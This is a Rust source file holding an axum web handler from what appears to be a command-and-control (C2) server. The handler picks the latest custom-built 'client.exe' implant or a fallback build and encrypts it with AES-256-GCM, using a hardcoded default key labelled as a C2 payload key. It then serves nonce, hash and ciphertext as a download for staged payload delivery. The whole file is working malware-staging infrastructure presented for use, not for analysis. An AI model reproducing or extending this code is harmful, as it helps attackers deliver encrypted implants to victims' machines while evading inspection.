use axum::extract::State;
use crate::state::AppState;

/// Default AES key — used as fallback if DB setting is missing.
pub const DEFAULT_PAYLOAD_KEY: &[u8; 32] = b"cumster-c2-payload-aes256-key!!_";

pub async fn serve_payload(State(state): State<AppState>) -> axum::response::Response {
    let payload_key: [u8; 32] = {
        use sqlx::Row;
        let key_str = sqlx::query("SELECT value FROM settings WHERE key = 'payload_key'")
            .fetch_optional(&state.db)
            .await
            .ok()
            .flatten().map_or_else(|| String::from_utf8_lossy(DEFAULT_PAYLOAD_KEY).to_string(), |row| row.get::<String, _>("value"));
        
        let mut key = [0u8; 32];
        if key_str.len() == 64 {
            for i in 0..32 {
                if let Ok(b) = u8::from_str_radix(&key_str[i*2..i*2+2], 16) {
                    key[i] = b;
                }
            }
        } else {
            let bytes = key_str.as_bytes();
            let len = bytes.len().min(32);
            key[..len].copy_from_slice(&bytes[..len]);
        }
        tracing::info!("Loaded payload key.");
        key
    };

    // 1. Locate dynamic payload directory or fall back to target release/debug
    let mut serving_path = None;

    // Check database for the latest successfully completed client build
    use sqlx::Row;
    let latest_successful_build: Option<i64> = sqlx::query(
        "SELECT id FROM builds WHERE status = 'success' ORDER BY id DESC LIMIT 1"
    )
    .fetch_optional(&state.db)
    .await
    .ok()
    .flatten()
    .map(|row| row.get::<i64, _>("id"));

    let manifest_dir = env!("CARGO_MANIFEST_DIR");
    let payload_dir = std::path::PathBuf::from(manifest_dir).join("payload");

    if let Some(build_id) = latest_successful_build {
        let dynamic_client_name = format!("client_{}.exe", build_id);
        let dynamic_path = payload_dir.join(&dynamic_client_name);
        if dynamic_path.exists() {
            tracing::info!("Found latest customized client payload: {:?}", dynamic_path);
            serving_path = Some(dynamic_path);
        }
    }

    let path = if let Some(sp) = serving_path {
        sp
    } else {
        let release_path = std::path::PathBuf::from(manifest_dir).join("../../../target/release/client.exe");
        let debug_path = std::path::PathBuf::from(manifest_dir).join("../../../target/debug/client.exe");

        if release_path.exists() {
            release_path
        } else if debug_path.exists() {
            debug_path
        } else {
            return axum::response::Response::builder()
                .status(axum::http::StatusCode::NOT_FOUND)
                .body(axum::body::Body::from("Payload template not found on disk"))
                .unwrap();
        }
    };

    match std::fs::read(&path) {
        Ok(plaintext) => {
            tracing::info!(
                "Serving encrypted payload from {:?} ({} bytes)",
                path,
                plaintext.len()
            );

            use aes_gcm::{
                aead::{Aead, KeyInit, OsRng},
                AeadCore, Aes256Gcm,
            };

            let cipher = Aes256Gcm::new_from_slice(&payload_key).unwrap();
            let nonce = Aes256Gcm::generate_nonce(&mut OsRng);
            let hash = blake3::hash(&plaintext);

            let ciphertext = match cipher.encrypt(&nonce, plaintext.as_ref()) {
                Ok(ct) => ct,
                Err(_) => {
                    return axum::response::Response::builder()
                        .status(axum::http::StatusCode::INTERNAL_SERVER_ERROR)
                        .body(axum::body::Body::from("Encryption failed"))
                        .unwrap();
                }
            };

            let mut wire = Vec::with_capacity(12 + 32 + ciphertext.len());
            wire.extend_from_slice(nonce.as_slice());
            wire.extend_from_slice(hash.as_bytes());
            wire.extend_from_slice(&ciphertext);

            axum::response::Response::builder()
                .status(axum::http::StatusCode::OK)
                .header("Content-Type", "application/octet-stream")
                .body(axum::body::Body::from(wire))
                .unwrap()
        }
        Err(e) => {
            tracing::error!("Failed to read payload from disk at {:?}: {}", path, e);
            axum::response::Response::builder()
                .status(axum::http::StatusCode::INTERNAL_SERVER_ERROR)
                .body(axum::body::Body::from("Failed to read payload from disk"))
                .unwrap()
        }
    }
}


